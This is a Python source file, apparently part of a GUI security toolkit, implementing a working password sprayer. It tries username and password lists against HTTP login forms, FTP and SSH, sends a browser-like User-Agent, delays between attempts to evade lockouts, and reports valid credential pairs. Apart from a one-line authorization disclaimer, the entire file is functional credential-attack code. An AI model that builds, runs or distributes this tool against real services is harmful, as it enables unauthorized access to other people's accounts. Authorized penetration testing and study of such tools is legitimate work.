"""Password sprayer: HTTP form, FTP and SSH with per-attempt delay."""

import time
import urllib.request
import urllib.error
import urllib.parse
import ftplib
from tkinter import ttk, filedialog

from utils import BaseTab

PROTOCOLS = ["http-form", "ftp", "ssh"]


class SprayTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Password Sprayer",
                         "Try one password across many users (or a password list "
                         "across users) against an HTTP login form, FTP or SSH. "
                         "Has a delay between attempts to avoid lockouts. "
                         "Only against accounts you are authorized to test.")

        self.label("proto")
        self.proto = ttk.Combobox(self.controls, values=PROTOCOLS, width=10,
                                  state="readonly")
        self.proto.set("http-form")
        self.proto.pack(side="left", padx=(0, 6))
        self.label("target")
        self.target = self.entry(30)
        self.target.insert(0, "https://target.example/login")
        self.label("port")
        self.port = self.entry(6)
        self.port.insert(0, "22")

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 6), before=self.output)
        ttk.Label(row2, text="users file").pack(side="left", padx=(0, 4))
        self.users = ttk.Entry(row2, width=24)
        self.users.pack(side="left", padx=(0, 4))
        ttk.Button(row2, text="Browse", command=self.pick_users).pack(side="left", padx=(0, 8))
        ttk.Label(row2, text="passwords (file or one)").pack(side="left", padx=(0, 4))
        self.passwords = ttk.Entry(row2, width=22)
        self.passwords.pack(side="left", padx=(0, 4))
        ttk.Button(row2, text="Browse", command=self.pick_passwords).pack(side="left")

        row3 = ttk.Frame(self)
        row3.pack(fill="x", pady=(0, 6), before=self.output)
        ttk.Label(row3, text="user field").pack(side="left", padx=(0, 4))
        self.userfield = ttk.Entry(row3, width=10)
        self.userfield.insert(0, "username")
        self.userfield.pack(side="left", padx=(0, 8))
        ttk.Label(row3, text="pass field").pack(side="left", padx=(0, 4))
        self.passfield = ttk.Entry(row3, width=10)
        self.passfield.insert(0, "password")
        self.passfield.pack(side="left", padx=(0, 8))
        ttk.Label(row3, text="success string").pack(side="left", padx=(0, 4))
        self.success = ttk.Entry(row3, width=16)
        self.success.insert(0, "dashboard")
        self.success.pack(side="left", padx=(0, 8))
        ttk.Label(row3, text="delay s").pack(side="left", padx=(0, 4))
        self.delay = ttk.Entry(row3, width=5)
        self.delay.insert(0, "1")
        self.delay.pack(side="left", padx=(0, 8))
        ttk.Button(row3, text="Start", command=self.do_start).pack(side="left")

        self.log("[spray] set proto + target, load users, provide a password or "
                 "list, then start. http-form needs a success string from a good login.")

    def pick_users(self):
        path = filedialog.askopenfilename(title="users file")
        if path:
            self.users.delete(0, "end")
            self.users.insert(0, path)

    def pick_passwords(self):
        path = filedialog.askopenfilename(title="passwords file")
        if path:
            self.passwords.delete(0, "end")
            self.passwords.insert(0, path)

    def _load(self, path: str) -> list[str]:
        with open(path, errors="replace") as f:
            return [line.rstrip("\r\n") for line in f if line.strip()]

    def do_start(self):
        proto = self.proto.get()
        try:
            users = self._load(self.users.get().strip())
        except OSError as e:
            self.log(f"[!] users: {e}")
            return
        pw_spec = self.passwords.get().strip()
        if not pw_spec:
            self.log("[!] provide a password or passwords file")
            return
        try:
            passwords = self._load(pw_spec)
        except OSError:
            passwords = [pw_spec]
        try:
            delay = float(self.delay.get() or "1")
            port = int(self.port.get() or "22")
        except ValueError:
            self.log("[!] bad delay/port")
            return
        self.log(f"[*] {proto}: {len(users)} users x {len(passwords)} passwords "
                 f"= {len(users) * len(passwords)} attempts, {delay}s delay")
        self.run_bg(self._spray, proto, users, passwords, delay, port)

    def _attempt(self, proto, target, port, user, pw) -> bool:
        if proto == "ftp":
            try:
                ftp = ftplib.FTP()
                ftp.connect(target, port, timeout=10)
                ftp.login(user, pw)
                ftp.quit()
                return True
            except Exception:
                return False
        if proto == "ssh":
            try:
                import paramiko
                c = paramiko.SSHClient()
                c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                c.connect(target, port=port, username=user, password=pw,
                          timeout=10, allow_agent=False, look_for_keys=False)
                c.close()
                return True
            except ImportError:
                raise RuntimeError("paramiko not installed")
            except Exception:
                return False
        # http-form
        uf = self.userfield.get()
        pf = self.passfield.get()
        needle = self.success.get()
        data = urllib.parse.urlencode({uf: user, pf: pw}).encode()
        req = urllib.request.Request(
            target, data=data,
            headers={"User-Agent": "Mozilla/5.0"})
        try:
            with urllib.request.urlopen(req, timeout=10) as r:
                body = r.read().decode(errors="replace")
            return bool(needle) and needle in body
        except urllib.error.HTTPError as e:
            body = e.read().decode(errors="replace")
            return bool(needle) and needle in body
        except Exception:
            return False

    def _spray(self, proto, users, passwords, delay, port):
        target = self.target.get().strip()
        hits = []
        for user in users:
            for pw in passwords:
                try:
                    ok = self._attempt(proto, target, port, user, pw)
                except RuntimeError as e:
                    self.log(f"[!] {e}")
                    return
                if ok:
                    hits.append((user, pw))
                    self.log(f"[+] HIT {user}:{pw}")
                else:
                    self.log(f"[-] {user}:{pw}")
                time.sleep(delay)
        self.log(f"[*] done. {len(hits)} valid: {hits}")
